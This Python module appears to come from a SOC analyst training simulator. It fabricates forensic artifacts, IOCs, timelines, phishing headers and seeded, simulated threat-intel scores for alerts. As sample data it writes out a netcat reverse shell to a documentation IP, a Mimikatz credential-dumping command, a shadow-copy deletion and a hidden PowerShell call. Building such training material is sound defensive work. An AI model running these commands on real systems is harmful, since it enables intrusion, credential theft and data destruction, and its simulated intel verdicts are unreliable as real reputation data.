"""Deterministic forensic enrichment, IOC extraction, CMDB/change context, and threat-intel lookup."""

from __future__ import annotations

import hashlib
import ipaddress
import re
from datetime import datetime, timedelta
from typing import Any

from .schemas import (
    AssetContext,
    ChangeContext,
    ForensicArtifact,
    IdentityContext,
    InvestigationWorkbench,
    ObservableIOC,
    ThreatIntelReport,
    TimelineEvent,
)

FILE_RE = re.compile(r"([A-Za-z0-9_./\\-]+\.(?:exe|dll|ps1|sh|py|php|bat|bin|locked|encrypted|cli-tool))", re.IGNORECASE)
UNIX_BIN_RE = re.compile(r"(\./target/debug/[A-Za-z0-9_-]+|/var/www/[A-Za-z0-9_./-]+)")
DOMAIN_RE = re.compile(r"\b([a-z0-9-]+(?:\.[a-z0-9-]+)*\.(?:com|net|org|dom|example|io|ru|xyz|top|info))\b", re.IGNORECASE)
URL_RE = re.compile(r"(hxxps?://[^\s\"']+|https?://[^\s\"']+)", re.IGNORECASE)
CVE_RE = re.compile(r"(CVE-\d{4}-\d{4,7})", re.IGNORECASE)
CHG_RE = re.compile(r"(CHG-\d{4}-\d+)", re.IGNORECASE)
ENCODED_CMD_RE = re.compile(r"-EncodedCommand\s+([A-Za-z0-9+/=]{16,})", re.IGNORECASE)

# RFC 5737 documentation/TEST-NET ranges represent realistic EXTERNAL IPs in training labs.
# Python's ipaddress.is_private returns True for them, so exclude them explicitly.
_RFC1918_NETS = (
    ipaddress.ip_network("10.0.0.0/8"),
    ipaddress.ip_network("172.16.0.0/12"),
    ipaddress.ip_network("192.168.0.0/16"),
    ipaddress.ip_network("127.0.0.0/8"),
)


def _is_private_ip(ip_str: str) -> bool:
    try:
        addr = ipaddress.ip_address(ip_str.strip())
    except ValueError:
        return False
    return any(addr in net for net in _RFC1918_NETS)


def _deterministic_sha256(seed_text: str) -> str:
    return hashlib.sha256(seed_text.encode("utf-8")).hexdigest()


def _parse_base_time(ts_str: str) -> datetime:
    for fmt in ("%Y-%m-%d %H:%M", "%Y-%m-%d %H:%M:%S", "%Y-%m-%dT%H:%M:%S"):
        try:
            return datetime.strptime(ts_str.strip(), fmt)
        except ValueError:
            continue
    return datetime(2025, 8, 1, 10, 0)


def _fmt_offset_time(base: datetime, delta_minutes: int) -> str:
    dt = base + timedelta(minutes=delta_minutes)
    return dt.strftime("%Y-%m-%d %H:%M:%S")


def _extract_file_name(raw_log: str, description: str, event_type: str) -> str:
    combined = f"{raw_log} {description}"
    m_unix = UNIX_BIN_RE.search(combined)
    if m_unix:
        return m_unix.group(1)
    m_file = FILE_RE.search(combined)
    if m_file:
        return m_file.group(1)
    defaults = {
        "Malware Detected": "payload_dropper.exe",
        "Web Shell Detected": "/var/www/html/uploads/shell.php",
        "Credential Dumping Attempt": "procdump64.exe",
        "Malicious Script Execution": "update_script.ps1",
        "Suspicious Process": "unknown_helper.exe",
        "Ransomware Activity": "locker_svc.exe",
    }
    return defaults.get(event_type, "")


def _infer_os(asset: str, event_type: str, raw_log: str) -> str:
    low = f"{asset} {raw_log}".lower()
    if any(k in low for k in ("win", "powershell", ".exe", "lsass", "mimikatz", "rds", "sysmon")):
        return "Windows 11 / Server 2022"
    if any(k in low for k in ("macbook", "cargo", "darwin")):
        return "macOS 15 Sequoia"
    if any(k in low for k in ("aws", "cloud", "iam")):
        return "AWS Cloud / IAM Control Plane"
    if any(k in low for k in ("firewall", "ids", "nms", "mail-relay")):
        return "Network / Linux Appliance"
    if any(k in low for k in ("db-", "web-", "srv", "sshd", "/var/www", "app-srv")):
        return "Ubuntu 22.04 LTS"
    if event_type in ("Privilege Escalation", "Credential Dumping Attempt", "Malware Detected"):
        return "Windows 11 Enterprise"
    return "Corporate Endpoint / Linux"


def _infer_asset_profile(alert: dict[str, Any]) -> AssetContext:
    asset = str(alert.get("asset") or "unassigned-host")
    location = str(alert.get("location") or "Unknown")
    username = str(alert.get("username") or "")
    raw_log = str(alert.get("raw_log") or "")
    event_type = str(alert.get("event_type") or "")
    low = asset.lower()

    if any(k in low for k in ("db-", "ad-dc", "exch", "billing", "aws-prod")):
        criticality = "Tier-0 / Critical Production"
        asset_type = "Production Server / Cloud"
    elif any(k in low for k in ("web-", "app-", "rds-", "server", "firewall", "mail-relay")):
        criticality = "Tier-1 / Infrastructure"
        asset_type = "Server / Network Appliance"
    elif any(k in low for k in ("nms", "scanner", "build-runner")):
        criticality = "Tier-2 / Infrastructure Tooling"
        asset_type = "Automation / Scanner Host"
    else:
        criticality = "Tier-3 / Standard Workstation"
        asset_type = "Employee Endpoint"

    owner = username if username else ("SecOps / Infrastructure Team" if "Tier-3" not in criticality else "IT Inventory Pool")
    status = "Online — Monitoring Active"
    if "disabled" in raw_log.lower():
        status = "Online — Restricted Access"

    return AssetContext(
        hostname=asset,
        os=_infer_os(asset, event_type, raw_log),
        asset_type=asset_type,
        criticality=criticality,
        owner=owner,
        location=location,
        status=status,
    )


def _infer_identity_context(alert: dict[str, Any]) -> IdentityContext:
    username = str(alert.get("username") or "").strip()
    location = str(alert.get("location") or "Corporate HQ")
    raw_log = str(alert.get("raw_log") or "")
    description = str(alert.get("description") or "")
    is_fp = bool(alert.get("is_false_positive"))

    if not username:
        return IdentityContext(
            username="N/A (Host/Network Event)",
            department="Infrastructure / System",
            role="System / Unauthenticated",
            account_status="N/A",
            baseline_location=location,
            travel_approved="N/A",
        )

    low_user = username.lower()
    if low_user.startswith("svc-") or low_user in ("www-data", "it-scanner", "backup-svc", "devops-bot"):
        dept = "Platform Engineering / SecOps"
        role = "Service / Automation Account"
    elif "cargo" in raw_log.lower() or "eng" in str(alert.get("asset") or "").lower():
        dept = "Software Engineering"
        role = "Senior Systems Engineer"
    elif low_user in ("rajesh", "john", "peter", "mohit"):
        dept = "IT & Operations"
        role = "Standard Domain User" if "non-admin" in description.lower() else "Operations Specialist"
    else:
        dept = "Corporate Operations"
        role = "Standard Domain User"

    account_status = "Disabled (Terminated/Inactive)" if "disabled" in f"{raw_log} {description}".lower() else "Active (MFA Enrolled)"

    travel_approved = "N/A"
    if alert.get("event_type") == "Suspicious Login":
        travel_approved = "Yes — Approved Travel Itinerary" if is_fp else "No — No Travel Request on File"
    elif alert.get("event_type") == "Failed MFA Attempt":
        travel_approved = "Local Office / Normal Baseline"

    return IdentityContext(
        username=username,
        department=dept,
        role=role,
        account_status=account_status,
        baseline_location=location,
        travel_approved=travel_approved,
    )


def _infer_change_context(alert: dict[str, Any]) -> ChangeContext:
    raw_log = str(alert.get("raw_log") or "")
    description = str(alert.get("description") or "")
    combined = f"{raw_log} {description}"
    is_fp = bool(alert.get("is_false_positive"))

    chg_match = CHG_RE.search(combined)
    if chg_match:
        return ChangeContext(
            has_active_change=True,
            ticket_id=chg_match.group(1),
            window="Approved Maintenance Window",
            summary=f"Authorized activity logged under change ticket {chg_match.group(1)} for {alert.get('asset') or 'target host'}.",
        )

    if is_fp and any(k in combined.lower() for k in ("maintenance", "scheduled", "monitoring tool", "jenkins", "pipeline", "nessus")):
        return ChangeContext(
            has_active_change=True,
            ticket_id=f"CHG-2025-{100 + (int(alert['id']) % 800)}",
            window="Scheduled Ops / CI-CD Window",
            summary=f"Scheduled automation/maintenance task registered for {alert.get('asset') or 'host'} ({alert.get('username') or 'system'}).",
        )

    return ChangeContext(
        has_active_change=False,
        ticket_id="None",
        window="No active maintenance window",
        summary="No approved change requests, software rollouts, or scanner windows match this host and timestamp.",
    )


def _build_forensics(alert: dict[str, Any]) -> tuple[str, list[str], list[ForensicArtifact]]:
    event_type = str(alert.get("event_type") or "")
    raw_log = str(alert.get("raw_log") or "")
    description = str(alert.get("description") or "")
    username = str(alert.get("username") or "user")
    asset = str(alert.get("asset") or "host-01")
    is_fp = bool(alert.get("is_false_positive"))
    file_name = _extract_file_name(raw_log, description, event_type)
    file_hash = _deterministic_sha256(f"{alert['id']}:{file_name}:{event_type}")

    if event_type in ("Malware Detected", "Ransomware Activity", "Suspicious Process", "Credential Dumping Attempt", "Malicious Script Execution", "Privilege Escalation", "Web Shell Detected"):
        if file_name.startswith("./") or file_name.startswith("/"):
            full_path = file_name if file_name.startswith("/") else f"/Users/{username}/projects/cli-tool/{file_name[2:]}"
        elif "win" in asset.lower() or "laptop" in asset.lower() or "wkstn" in asset.lower() or file_name.endswith(".exe"):
            base_dir = f"C:\\Users\\{username}\\Downloads" if "downloader" in file_name or not is_fp else f"C:\\ProgramData\\CI-Runner\\releases"
            full_path = f"{base_dir}\\{file_name}" if "\\" not in file_name else file_name
        else:
            full_path = f"/opt/app/{file_name}"

        if event_type == "Malware Detected":
            tree = ["chrome.exe (PID 4120)", "explorer.exe (PID 5312)", f"{file_name} (PID 8844)"]
            signer = "Unsigned (No Authenticode Signature)"
            cmdline = f'"{full_path}" --quiet --persist'
        elif event_type == "Suspicious Process" and is_fp:
            tree = ["zsh (PID 1904)", "cargo (PID 6210)", f"{full_path} --help (PID 6302)"]
            signer = "Ad-hoc Local Developer Build (Cargo)"
            cmdline = f"{full_path} --help"
        elif event_type == "Malicious Script Execution" and is_fp:
            tree = ["jenkins-agent.service (PID 1120)", "powershell.exe -NoProfile -EncodedCommand ... (PID 4490)"]
            signer = "Signed Internal Pipeline Script (Release #4821)"
            cmdline = "powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand JAByAGUAbABlAGEAcwBl..."
        elif event_type == "Privilege Escalation":
            tree = ["explorer.exe (PID 2410)", "cmd.exe (PID 5012)", "powershell.exe [Token: NT AUTHORITY\\SYSTEM] (PID 7781)"]
            signer = "Microsoft Windows Signed Binary (Abused Token)"
            cmdline = "powershell.exe -nop -w hidden -c whoami /priv"
        elif event_type == "Credential Dumping Attempt":
            tree = ["cmd.exe (PID 3102)", f"{file_name} (PID 6940)", "OpenProcess(lsass.exe, PROCESS_VM_READ)"]
            signer = "Unsigned / Non-Microsoft Binary"
            cmdline = f"{file_name} privilege::debug sekurlsa::logonpasswords"
        elif event_type == "Web Shell Detected":
            tree = ["nginx (PID 902)", "php-fpm: www-data (PID 1144)", "/bin/sh -> outbound TCP/4444 (PID 9120)"]
            signer = "N/A (Interpreted PHP Script in Webroot)"
            cmdline = "/bin/sh -c id; uname -a; nc 198.51.100.99 4444 -e /bin/sh"
        elif event_type == "Ransomware Activity":
            tree = ["explorer.exe (PID 3310)", f"{file_name} (PID 9012)", "vssadmin.exe delete shadows /all /quiet"]
            signer = "Unsigned Binary"
            cmdline = f"{full_path} --encrypt-docs --ext=.locked"
        else:
            tree = ["services.exe (PID 712)", "cmd.exe (PID 4018)", f"{file_name} (PID 6190)"]
            signer = "Unsigned Binary"
            cmdline = f'"{full_path}"'

        artifacts = [
            ForensicArtifact(label="File / Binary Path", value=full_path, mono=True),
            ForensicArtifact(label="SHA-256 Hash", value=file_hash, mono=True),
            ForensicArtifact(label="Digital Signature", value=signer),
            ForensicArtifact(label="Command Line", value=cmdline, mono=True),
        ]
        return "Endpoint Process & File Forensics", tree, artifacts

    if event_type == "Phishing Email":
        domain_m = DOMAIN_RE.search(f"{raw_log} {description}")
        domain = domain_m.group(1) if domain_m else "strangedomain.com"
        auth_result = "SPF=PASS | DKIM=PASS | DMARC=PASS" if is_fp else "SPF=FAIL | DKIM=NONE | DMARC=FAIL"
        artifacts = [
            ForensicArtifact(label="Mail Auth Headers", value=auth_result, mono=True),
            ForensicArtifact(label="Referenced Domain", value=domain, mono=True),
            ForensicArtifact(label="Attachment / Payload", value="None (URL Only)" if "link" in description.lower() else "Quarantined MIME Body"),
            ForensicArtifact(label="Delivery Disposition", value="Quarantined by Keyword Filter" if is_fp else "Delivered to Inbox — User Reported"),
        ]
        return "Email Gateway Header & Link Forensics", ["SMTP Gateway -> Header Inspection -> User Mailbox"], artifacts

    if event_type in ("Suspicious DNS Query", "Data Exfiltration Attempt", "Exploit Attempt", "Port Scan"):
        domain_m = DOMAIN_RE.search(f"{raw_log} {description}")
        cve_m = CVE_RE.search(f"{raw_log} {description}")
        artifacts = [
            ForensicArtifact(label="Protocol / Port", value="TCP/443 or TCP/80" if event_type != "Suspicious DNS Query" else "UDP/53 (DNS TXT/A)", mono=True),
            ForensicArtifact(label="Sensor Action", value="Blocked" if "blocked" in f"{raw_log} {description}".lower() else "Detected / Logged"),
        ]
        if domain_m:
            artifacts.append(ForensicArtifact(label="Queried Domain", value=domain_m.group(1), mono=True))
        if cve_m:
            artifacts.append(ForensicArtifact(label="Target Signature / CVE", value=cve_m.group(1).upper(), mono=True))
        if "2.3gb" in raw_log.lower():
            artifacts.append(ForensicArtifact(label="Outbound Volume", value="2.3 GB over unencrypted HTTP", mono=True))
        return "Network & Sensor Packet Forensics", [f"{alert.get('source_ip')} -> {alert.get('destination_ip') or asset} ({alert.get('detection_tool')})"], artifacts

    # Auth / Login / Brute-force / MFA / Unauthorized Access
    artifacts = [
        ForensicArtifact(label="Auth Protocol", value=alert.get("detection_tool") or "SSO / VPN / SSH", mono=True),
        ForensicArtifact(label="Target Account", value=username or "Unknown", mono=True),
        ForensicArtifact(label="Source IP", value=str(alert.get("source_ip") or "N/A"), mono=True),
        ForensicArtifact(label="Session Outcome", value="4th Attempt Succeeded (Same Device)" if (event_type == "Failed MFA Attempt" and is_fp) else "Auth Anomaly Flagged"),
    ]
    return "Authentication & Session Forensics", [f"User:{username} -> {alert.get('source_ip')} -> {asset}"], artifacts


def _extract_observables(alert: dict[str, Any], artifacts: list[ForensicArtifact]) -> list[ObservableIOC]:
    observables: list[ObservableIOC] = []
    seen: set[str] = set()

    def add_obs(ioc_type: str, value: str, context: str) -> None:
        cleaned = value.strip()
        if not cleaned or cleaned in ("0.0.0.0", "N/A") or cleaned in seen:
            return
        seen.add(cleaned)
        ioc_id = hashlib.md5(f"{ioc_type}:{cleaned}".encode("utf-8")).hexdigest()[:10]
        observables.append(ObservableIOC(id=ioc_id, ioc_type=ioc_type, value=cleaned, context=context))

    add_obs("ip", str(alert.get("source_ip") or ""), "Source IP")
    add_obs("ip", str(alert.get("destination_ip") or ""), "Destination IP")

    combined = f"{alert.get('raw_log', '')} {alert.get('description', '')}"
    for m in URL_RE.finditer(combined):
        add_obs("url", m.group(1), "URL in telemetry")
    for m in DOMAIN_RE.finditer(combined):
        add_obs("domain", m.group(1), "Domain observed in log")

    for art in artifacts:
        if art.label == "SHA-256 Hash":
            add_obs("hash", art.value, "Extracted Binary SHA-256")
        elif art.label == "File / Binary Path":
            add_obs("file", art.value, "Observed File Path")

    return observables


def _build_timeline(alert: dict[str, Any]) -> list[TimelineEvent]:
    base = _parse_base_time(str(alert.get("timestamp") or ""))
    event_type = str(alert.get("event_type") or "")
    asset = str(alert.get("asset") or "endpoint")
    user = str(alert.get("username") or "system")
    src = str(alert.get("source_ip") or "0.0.0.0")
    tool = str(alert.get("detection_tool") or "SIEM")
    is_fp = bool(alert.get("is_false_positive"))

    if event_type == "Malware Detected":
        return [
            TimelineEvent(offset="-11m", timestamp=_fmt_offset_time(base, -11), source="EmailGateway", event=f"Inbound message opened by {user} on {asset}"),
            TimelineEvent(offset="-3m", timestamp=_fmt_offset_time(base, -3), source="WebProxy", event=f"HTTP GET payload download initiated from {asset} ({src})"),
            TimelineEvent(offset="0m", timestamp=_fmt_offset_time(base, 0), source=tool, event=str(alert.get("raw_log") or alert.get("description")), highlight=True),
            TimelineEvent(offset="+1m", timestamp=_fmt_offset_time(base, 1), source="Sysmon", event="Process attempted HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run persistence write"),
        ]

    if event_type == "Failed MFA Attempt" and is_fp:
        return [
            TimelineEvent(offset="-2m", timestamp=_fmt_offset_time(base, -2), source="AuthServer", event=f"Primary password verified for {user} from {src} ({asset})"),
            TimelineEvent(offset="-1m", timestamp=_fmt_offset_time(base, -1), source="AuthServer", event="MFA OTP challenge failed x3 within 25 seconds (same device fingerprint)"),
            TimelineEvent(offset="0m", timestamp=_fmt_offset_time(base, 0), source=tool, event=str(alert.get("raw_log") or alert.get("description")), highlight=True),
            TimelineEvent(offset="+1m", timestamp=_fmt_offset_time(base, 1), source="M365", event=f"Normal Outlook / Teams token refresh completed for {user} in {alert.get('location')}"),
        ]

    if event_type == "Brute-force":
        return [
            TimelineEvent(offset="-4m", timestamp=_fmt_offset_time(base, -4), source=tool, event=f"Repeated authentication failures (7 attempts) targeting {user} on {asset}"),
            TimelineEvent(offset="0m", timestamp=_fmt_offset_time(base, 0), source=tool, event=str(alert.get("raw_log") or alert.get("description")), highlight=True),
            TimelineEvent(offset="+1m", timestamp=_fmt_offset_time(base, 1), source="Auditd", event=f"Interactive shell session opened for {user} from {src}"),
            TimelineEvent(offset="+2m", timestamp=_fmt_offset_time(base, 2), source="Network", event=f"Outbound directory enumeration / curl check initiated from {asset}"),
        ]

    if is_fp:
        return [
            TimelineEvent(offset="-5m", timestamp=_fmt_offset_time(base, -5), source="ChangeMgmt", event=f"Scheduled job / maintenance check initiated on {asset}"),
            TimelineEvent(offset="0m", timestamp=_fmt_offset_time(base, 0), source=tool, event=str(alert.get("raw_log") or alert.get("description")), highlight=True),
            TimelineEvent(offset="+2m", timestamp=_fmt_offset_time(base, 2), source=tool, event="Activity completed within expected baseline scope; zero follow-on anomalies"),
        ]

    return [
        TimelineEvent(offset="-6m", timestamp=_fmt_offset_time(base, -6), source="Identity/Network", event=f"Initial connection observed involving {src} and {asset}"),
        TimelineEvent(offset="0m", timestamp=_fmt_offset_time(base, 0), source=tool, event=str(alert.get("raw_log") or alert.get("description")), highlight=True),
        TimelineEvent(offset="+2m", timestamp=_fmt_offset_time(base, 2), source="Telemetry", event=f"Follow-up state check recorded on {asset}; host remains active pending triage"),
    ]


def _build_email_headers(alert: dict[str, Any]) -> str:
    if str(alert.get("event_type") or "") != "Phishing Email":
        return ""
    is_fp = bool(alert.get("is_false_positive"))
    raw = str(alert.get("raw_log") or "")
    recipient = str(alert.get("username") or "user")
    ts = str(alert.get("timestamp") or "2025-08-01 10:39")
    src_ip = str(alert.get("source_ip") or "198.51.100.77")

    if is_fp:
        return "\n".join([
            f"Delivered-To: {recipient}@acme-corp.com",
            f"Received: from mail.secweekly.example ({src_ip}) by mx.acme-corp.com; {ts} +0000",
            "From: Security Weekly <newsletter@secweekly.example>",
            "Return-Path: <bounces@secweekly.example>",
            "Reply-To: newsletter@secweekly.example",
            "Subject: Urgent Invoice Compliance Digest - August Edition",
            "Authentication-Results: mx.acme-corp.com; spf=pass (sender IP authorized); dkim=pass header.d=secweekly.example; dmarc=pass action=none header.from=secweekly.example",
        ])

    domain_m = DOMAIN_RE.search(raw)
    bad_domain = domain_m.group(1) if domain_m else "strangedomain.com"
    return "\n".join([
        f"Delivered-To: {recipient}@acme-corp.com",
        f"Received: from vps-relay-44.{bad_domain} ({src_ip}) by mx.acme-corp.com; {ts} +0000",
        'From: "Acme Billing Desk" <billing@acme-corp.com>',
        f"Return-Path: <bounce@{bad_domain}>",
        f"Reply-To: accounts@{bad_domain}",
        "Subject: Action Required: Overdue Invoice #88412",
        f"Authentication-Results: mx.acme-corp.com; spf=fail (domain of {bad_domain} does not designate {src_ip}); dkim=none; dmarc=fail action=none header.from=acme-corp.com",
    ])


def build_investigation_workbench(alert: dict[str, Any]) -> InvestigationWorkbench:
    """Build full multi-panel investigation evidence for an alert without answer spoilers."""
    title, tree, artifacts = _build_forensics(alert)
    observables = _extract_observables(alert, artifacts)
    enc_m = ENCODED_CMD_RE.search(str(alert.get("raw_log") or ""))
    return InvestigationWorkbench(
        forensics_title=title,
        process_tree=tree,
        artifacts=artifacts,
        observables=observables,
        asset_context=_infer_asset_profile(alert),
        identity_context=_infer_identity_context(alert),
        change_context=_infer_change_context(alert),
        timeline=_build_timeline(alert),
        encoded_command=enc_m.group(1) if enc_m else "",
        raw_email_headers=_build_email_headers(alert),
    )


def _seeded_int(seed: str, low: int, high: int) -> int:
    digest = hashlib.sha256(seed.encode("utf-8")).digest()
    return low + (int.from_bytes(digest[:4], "big") % (high - low + 1))


def lookup_ioc_report(alert: dict[str, Any], ioc_id: str) -> ThreatIntelReport | None:
    """Simulate realistic, varied Threat Intel lookups (including gray-area scores)."""
    workbench = build_investigation_workbench(alert)
    target = next((o for o in workbench.observables if o.id == ioc_id), None)
    if not target:
        return None

    is_fp = bool(alert.get("is_false_positive"))
    raw_low = f"{alert.get('raw_log', '')} {alert.get('description', '')}".lower()
    seed = f"{target.ioc_type}:{target.value}:{alert.get('id')}"

    if target.ioc_type == "hash":
        if is_fp:
            # Realistic gray-area: some unsigned dev binaries trigger 1-2 heuristic engines!
            hits = _seeded_int(seed, 0, 2) if "target/debug" in raw_low else 0
            return ThreatIntelReport(
                ioc_id=target.id,
                ioc_type=target.ioc_type,
                value=target.value,
                provider="VirusTotal File Intel (Simulated)",
                verdict_badge=f"{hits} / 72 Engines",
                confidence_score="Unverified / Low Risk" if hits else "0% Detections",
                summary=(
                    f"{hits} generic ML heuristic flag(s) detected on an unsigned local build — verify parent process and workspace path."
                    if hits
                    else "No AV/EDR vendor engines flag this SHA-256 hash. Verify signer and execution context before closing."
                ),
                details={
                    "Detections": f"{hits} / 72 security vendors",
                    "File Reputation": "Unknown / Unlisted Local Build",
                    "Sandbox Activity": "No persistence or outbound C2 beacons observed",
                    "First Seen": f"{_seeded_int(seed + ':age', 1, 9)} hours ago",
                },
            )
        # Varied real-world scores across malicious hashes (no single constant giveaway)
        hits = _seeded_int(seed, 28, 63)
        families = (
            "Trojan.GenericKD / Loader",
            "HackTool.Win64/CredentialDumper",
            "Trojan.PS.Downloader",
            "Ransom.Generic.Lock",
            "Backdoor.PHP.WebShell",
        )
        family = families[_seeded_int(seed + ":fam", 0, len(families) - 1)]
        conf = _seeded_int(seed + ":conf", 74, 96)
        return ThreatIntelReport(
            ioc_id=target.id,
            ioc_type=target.ioc_type,
            value=target.value,
            provider="VirusTotal File Intel (Simulated)",
            verdict_badge=f"{hits} / 72 Engines",
            confidence_score=f"{conf}% Risk Score",
            summary="Multiple EDR/AV engines report malicious classifications matching loader, credential access, or persistence behaviors.",
            details={
                "Detections": f"{hits} / 72 security vendors",
                "Family Label": family,
                "First Submission": f"{_seeded_int(seed + ':sub', 1, 19)} days ago",
                "Sandbox Indicators": "Suspicious child process / outbound socket / handle access",
            },
        )

    if target.ioc_type == "file":
        return ThreatIntelReport(
            ioc_id=target.id,
            ioc_type=target.ioc_type,
            value=target.value,
            provider="Endpoint Artifact Analyzer",
            verdict_badge="Developer Workspace" if "target/debug" in target.value else ("Temp / Downloads / Webroot" if any(k in target.value.lower() for k in ("downloads", "temp", "/var/www")) else "Observed Path"),
            confidence_score="Contextual",
            summary=f"Artifact path observed on {alert.get('asset') or 'host'}: {target.value}",
            details={
                "Path": target.value,
                "Directory Risk": "Low (Cargo build folder)" if "target/debug" in target.value else ("Elevated (Writable drop/webroot path)" if any(k in target.value.lower() for k in ("downloads", "temp", "/var/www")) else "Standard"),
            },
        )

    if target.ioc_type == "ip":
        if _is_private_ip(target.value):
            if target.value == str(alert.get("source_ip")) and is_fp and any(k in raw_low for k in ("nessus", "scanner", "10.10.11.15", "10.0.4.22")):
                return ThreatIntelReport(
                    ioc_id=target.id,
                    ioc_type=target.ioc_type,
                    value=target.value,
                    provider="Internal IPAM & Scanner Registry",
                    verdict_badge="Authorized Internal Scanner",
                    confidence_score="Internal Infrastructure",
                    summary="Registered internal SecOps / Network Monitoring infrastructure IP. Confirm CHG window matches alert timestamp.",
                    details={
                        "Subnet": "RFC1918 Internal Management",
                        "Registry": "Authorized Vulnerability / NMS Scanner",
                        "AbuseIPDB": "N/A (Private RFC1918)",
                    },
                )
            return ThreatIntelReport(
                ioc_id=target.id,
                ioc_type=target.ioc_type,
                value=target.value,
                provider="Internal IPAM Registry",
                verdict_badge="Internal RFC1918",
                confidence_score="Internal Host",
                summary="Private RFC1918 corporate address. Internal hosts can be compromised or used for lateral movement — check related SIEM logs.",
                details={
                    "Address Space": "Private RFC1918",
                    "Context": target.context,
                    "Guidance": "Correlate Windows Security 4624/4625 & Sysmon logs in Log Explorer.",
                },
            )

        # True Public / External IP (including RFC 5737 TEST-NET lab IPs!)
        if is_fp:
            abuse = _seeded_int(seed, 0, 8)
            return ThreatIntelReport(
                ioc_id=target.id,
                ioc_type=target.ioc_type,
                value=target.value,
                provider="AbuseIPDB & Whois (Simulated)",
                verdict_badge=f"{abuse}% Abuse Confidence",
                confidence_score="Low Risk / Known Infra",
                summary="External IP has minimal or zero abuse reports. Verify change ticket or sender authentication before closing.",
                details={
                    "Abuse Confidence": f"{abuse}%",
                    "ASN / Org": "Corporate / Approved Cloud Edge",
                    "Recent Reports": f"{_seeded_int(seed + ':rep', 0, 2)} in last 90 days",
                    "Country": "US / EU (Expected Peer)",
                },
            )

        # Varied external risk — includes a realistic gray-area band so students still correlate logs!
        abuse = _seeded_int(seed, 42, 95)
        reports = _seeded_int(seed + ":rep", 18, 284)
        asns = (
            "Unmanaged VPS Hosting (AS209xxx)",
            "Bulletproof Cloud Proxy (AS49xxx)",
            "Residential Proxy Exit Node",
            "Regional Hosting Provider (Unverified)",
        )
        asn = asns[_seeded_int(seed + ":asn", 0, len(asns) - 1)]
        return ThreatIntelReport(
            ioc_id=target.id,
            ioc_type=target.ioc_type,
            value=target.value,
            provider="AbuseIPDB & Threat Intel (Simulated)",
            verdict_badge=f"{abuse}% Abuse Confidence",
            confidence_score="High Risk External IP" if abuse >= 70 else "Moderate / Suspicious IP",
            summary="External IP appears in community abuse feeds for scanning, credential stuffing, or uncategorized C2 staging.",
            details={
                "Abuse Confidence": f"{abuse}%",
                "Total Reports": f"{reports} reports (last 90 days)",
                "ASN Type": asn,
                "Guidance": "Pivot in Log Explorer to check if other internal hosts communicated with this IP.",
            },
        )

    # domain or url
    if is_fp:
        return ThreatIntelReport(
            ioc_id=target.id,
            ioc_type=target.ioc_type,
            value=target.value,
            provider="Domain & URL Reputation (Simulated)",
            verdict_badge="0 / 90 Vendors",
            confidence_score="Established / Benign",
            summary="Domain has long-standing reputation and passes SPF/DKIM/DMARC alignment checks.",
            details={
                "Vendor Detections": "0 / 90",
                "Category": "Technology / Vendor Newsletter",
                "Domain Age": f"{_seeded_int(seed + ':age', 4, 9)} years",
            },
        )

    vendors = _seeded_int(seed, 6, 31)
    age_days = _seeded_int(seed + ":age", 2, 26)
    return ThreatIntelReport(
        ioc_id=target.id,
        ioc_type=target.ioc_type,
        value=target.value,
        provider="Domain & URL Reputation (Simulated)",
        verdict_badge=f"{vendors} / 90 Vendors",
        confidence_score="High Risk Domain" if vendors >= 14 else "Newly Registered / Suspicious",
        summary="Domain is newly registered or flagged across phishing/C2 threat feeds.",
        details={
            "Vendor Detections": f"{vendors} / 90 (Phishing / Malware / C2)",
            "Domain Age": f"{age_days} days (Newly Registered)",
            "DNS Record": "Dynamic A/TXT records with short TTL (60s)",
        },
    )
